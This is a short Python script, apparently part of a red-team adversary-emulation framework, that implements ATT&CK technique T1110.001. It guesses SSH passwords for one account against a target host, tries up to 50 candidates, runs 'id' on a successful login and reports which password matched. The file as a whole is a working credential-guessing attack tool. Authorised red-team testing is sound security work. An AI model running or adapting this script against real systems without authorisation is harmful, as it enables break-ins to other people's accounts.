# Author: Suhail Akhtar — Enhancement: ARTEX Red execution layer (technique script).
"""T1110.001 Password Guessing (bounded SSH password list for one account)."""
import os
import netprobe as np

target = os.environ.get("RED_TARGET", "").strip()
p = np.params()
username = (p.get("username") or "").strip()
password = p.get("password") or ""
candidates = np.split_list(p.get("passwords"))
if not candidates and password:
    candidates = [password]
port = np.parse_int(p.get("port"), 22, 1, 65535)
if not username or not candidates:
    np.emit({"target": target, "ok": False, "error": "username and passwords are required"}, code=2)
candidates = candidates[:50]
attempts = []
matched_index = None
for i, candidate in enumerate(candidates):
    res = np.ssh_exec(target, port, username, candidate, "id", timeout=15.0)
    if res.get("tool_missing"):
        np.emit({"target": target, "ok": False, "error": res.get("error", "ssh tool missing")}, code=1)
    attempts.append({"index": i, "ok": bool(res.get("ok")), "exit_code": res.get("exit_code")})
    if res.get("ok"):
        matched_index = i
        break
print("T1110.001 target=%s user=%s attempts=%d matched=%s" % (target, username, len(attempts), matched_index))
np.emit({"target": target, "username": username, "attempts": attempts, "attempts_made": len(attempts),
         "authenticated": matched_index is not None, "matched_index": matched_index})
